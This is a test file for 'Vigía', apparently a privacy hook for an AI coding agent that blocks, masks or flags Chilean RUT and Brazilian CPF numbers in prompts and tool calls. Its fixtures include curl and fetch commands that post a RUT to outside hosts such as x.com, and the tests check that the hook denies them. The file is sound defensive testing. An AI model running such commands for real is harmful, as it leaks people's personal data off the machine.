import { describe, expect, it } from "vitest";
import { decide } from "../core";
import { toEvidence } from "../evidence";

const today = new Date("2026-12-05");
const RUT = "12.345.678-5";

describe("decide", () => {
  it("deja pasar lo que no trae datos", () => {
    expect(decide({ hook_event_name: "UserPromptSubmit", prompt: "arregla el bug del login" }, { today }).action).toBe("allow");
    expect(decide({ hook_event_name: "PreToolUse", tool_name: "Bash", tool_input: { command: "npm test" } }, { today }).action).toBe("allow");
  });

  it("bloquea el prompt con RUT y ofrece la versión enmascarada", () => {
    const d = decide({ hook_event_name: "UserPromptSubmit", prompt: `el paciente ${RUT} no puede agendar` }, { today });
    expect(d.action).toBe("block_prompt");
    expect(d.maskedPrompt).toBe("el paciente [RUT·CL] no puede agendar");
    expect(d.laws).toEqual(["cl-21719"]);
    expect(d.message).toContain("exposición futura desde 2027-10-15");
    expect(d.message).not.toContain(RUT);
  });

  it("niega herramientas que sacan el dato fuera", () => {
    for (const [tool, input, dest] of [
      ["WebFetch", { url: `https://api.x.com/?rut=${RUT}` }, "api.x.com"],
      ["mcp__slack__post_message", { text: `cliente ${RUT}` }, "slack"],
      ["Bash", { command: `curl -d 'rut=${RUT}' https://x.com` }, "x.com"],
      ["Bash", { command: `curl -d 'rut=${RUT}' x.com` }, "fuera del equipo"],
    ] as const) {
      const d = decide({ hook_event_name: "PreToolUse", tool_name: tool, tool_input: input }, { today });
      expect(d.action, tool).toBe("deny_tool");
      expect(d.message).not.toContain(RUT);
      // Lo primero que se lee: qué se frenó y a dónde iba.
      expect(d.message).toMatch(new RegExp(`^🛡 Vigía frenó el envío: 1 RUT iba (a )?${dest.replace(/\./g, "\\.")}\\. No salió nada\\.`));
      // Al modelo: que no ofrezca saltarse Vigía y que use la etiqueta.
      expect(d.message).toContain("ni sugieras desactivar Vigía");
      expect(d.message).toContain("[RUT·CL]");
    }
  });

  it("enmascara la escritura local y conserva el resto de la entrada", () => {
    const d = decide({
      hook_event_name: "PreToolUse", tool_name: "Write",
      tool_input: { file_path: "src/log.ts", content: `console.log("RUT ${RUT}")` },
    }, { today });
    expect(d.action).toBe("mask_tool_input");
    expect(d.updatedInput).toEqual({ file_path: "src/log.ts", content: `console.log("RUT [RUT·CL]")` });
  });

  it("avisa cuando el resultado de una herramienta trae datos", () => {
    const d = decide({
      hook_event_name: "PostToolUse", tool_name: "Read",
      tool_response: { file: { content: `id,rut\n1,${RUT}\n2,529.982.247-25` } },
    }, { today });
    expect(d.action).toBe("warn_output");
    expect(d.laws).toEqual(["cl-21719", "br-lgpd"]);
    expect(d.message).toContain("1 RUT, 1 CPF");
  });

  it("la evidencia no contiene el dato", () => {
    const d = decide({ hook_event_name: "UserPromptSubmit", prompt: `rut ${RUT}`, session_id: "abc" }, { today });
    const ev = JSON.stringify(toEvidence(d, "abc", today));
    expect(ev).not.toContain("12345678");
    expect(ev).not.toContain(RUT);
    expect(ev).toContain("rut_cl");
  });
});
